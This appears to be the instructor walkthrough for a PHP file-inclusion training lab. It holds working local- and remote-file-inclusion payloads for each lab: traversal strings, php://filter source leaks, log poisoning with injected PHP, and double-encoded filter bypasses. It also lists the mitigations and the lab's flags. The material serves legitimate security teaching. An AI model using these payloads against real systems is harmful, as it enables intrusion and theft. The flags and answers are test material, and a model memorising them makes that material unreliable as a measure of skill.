<!--
© 2026 NullTack — nulltack.com
For authorised use only. See LICENSE.
-->
> **NullTack** · *Hack to Learn. Learn to Defend.*
> © 2026 NullTack — All Rights Reserved · Version 1.0 · November 2026 · nulltack.com

# LAB_GUIDE.md
**NullTack File Inclusion Lab — walkthroughs & instructor notes**

> [!NOTE]
> This guide contains spoilers. It is for instructors and for students who want
> to check their work. Try each lab from the live console first.

All flags use the format `NT{...}`. Submit the flag in a lab's **Challenge** box
to score it. Each hint costs score (−10% / −20% / −30%).

---

## Lab 01 — Intro to LFI
**Target:** `vuln/lab01.php?page=`
**Bug:** `include(__DIR__.'/pages/'.$_GET['page'])` — no validation.
**Solve:** `?page=../secret/flag01.txt`
The `../` climbs out of `pages/` to the planted flag.
**Flag:** `NT{lfi_reads_any_file_you_name}`
**Fix (Lab 08):** allowlist map or canonicalise-then-compare.

## Lab 02 — Stream Wrappers
**Target:** `vuln/lab02.php?page=` (appends `.php`)
**Solve:** `?page=php://filter/convert.base64-encode/resource=config`, then
base64-decode the output. The password field is the flag.
**Flag:** `NT{source_leak_is_not_execution}`
**Key point:** the filter only *reads* — it does not execute. `php://filter`
needs no special php.ini setting and works on PHP 8.

## Lab 03 — Remote File Inclusion
**Target:** `vuln/lab03.php?theme=`
**Solve (works out of the box):** `?theme=remote/evil.txt` — the bundled payload
contains PHP, so including it executes and prints the flag.
**Flag:** `NT{remote_include_needs_the_switch}`
**Remote variant (optional):** with `allow_url_include=On`, a `http://` URL to
the same payload also executes. That setting is Off by default and deprecated.

## Lab 04 — Log & Session Poisoning
**Target:** `vuln/lab04.php`
**Solve:**
1. Poison the log: `?log=<?php echo file_get_contents('secret/flag04.txt'); ?>`
   (or set your User-Agent to the same and request the page).
2. Include it: `?page=../lab04/access.log` — the injected PHP runs.
**Flag:** `NT{logs_you_control_become_code}`
**Real-world note:** on a well-run server the web user cannot read `access.log`
(root:adm 0640), so this needs a permissions mistake. The same idea applies to
PHP session files.

## Lab 05 — Traversal & Filters
**Target:** `vuln/lab05.php?level=N&page=` (use the console's raw-query mode:
type `level=1&page=....//secret/flag05.txt`)
- **Level 0:** `../secret/flag05.txt`
- **Level 1** (`str_replace('../','')`): `....//secret/flag05.txt`
- **Level 2** (contains-check): `..//secret/flag05.txt`
- **Level 3** (decode after filter): `%252e%252e%252fsecret%252fflag05.txt`
- **Level 4** (secure `realpath` + prefix): **cannot be bypassed** — this is the fix.
**Flag:** `NT{filters_are_not_allowlists}`
**Key point:** a single `%2e%2e%2f` does **not** beat a `$_GET` filter — PHP
decodes the query string before your code runs.

## Lab 06 — Extensions & Null Bytes
**Target:** `vuln/lab06.php?page=`
**Solve:** `?page=../secret/flag06.txt` — the extension allowlist accepts `.txt`
but never checks for traversal.
**Flag:** `NT{null_byte_died_in_php_5_3_4}`
**History:** `...%00.php` is rejected on PHP 8 — the null-byte truncation was
fixed in 5.3.4 (Dec 2010).

## Lab 07 — Playground
**Target:** `vuln/playground.php?page=` — no filtering. Combine everything:
traversal, `php://filter`, payload inclusion. No flag; free exploration.

## Lab 08 — Defense & Mitigation
Compare the four code snippets and select the **two** changes that actually stop
file inclusion: the **allowlist map** and **`realpath` + prefix check**. The
`str_replace` and extension checks are bypassable (you broke both in Labs 05–06).
**Flag (on correct answer):** `NT{canonicalise_then_compare}`

---

## Final assessment
30 questions across all modules (single- and multi-select). Unlock after Labs
01–06. You get a score, a per-module breakdown, and a review with explanations.

## Instructor notes
- Flags and answers are stored as SHA-256 hashes in each `module.json`; the
  assessment keys live server-side in `assessment/bank.json`. A student with
  filesystem access can read these — expected for a self-paced local lab.
- To reset a student's progress: the per-lab **Reset** button, or wipe
  `storage/database/lab.sqlite` and re-run `bin/install.php`.
- Difficulty: Labs 01–02 beginner, 03/05/06 intermediate, 04 advanced.

## Further reading (sources & credits)
The curriculum was written new for NullTack. These public resources cover the
same ground and informed the topic selection:
- OWASP Web Security Testing Guide — *Testing for Local/Remote File Inclusion*.
- OWASP Cheat Sheet Series — *File Path Traversal* and *Input Validation*.
- PHP Manual — *Supported Protocols and Wrappers*, `realpath`, `open_basedir`.
- TryHackMe — *File Inclusion* room (concept reference).
- Rana Khalil — *Directory Traversal* course slides (concept reference).

No text, code, or images from those sources are reproduced in this project.

---
This document is intended for authorised NullTack students and instructors only.
Redistribution without written permission is prohibited.
© 2026 NullTack. All rights reserved. nulltack.com
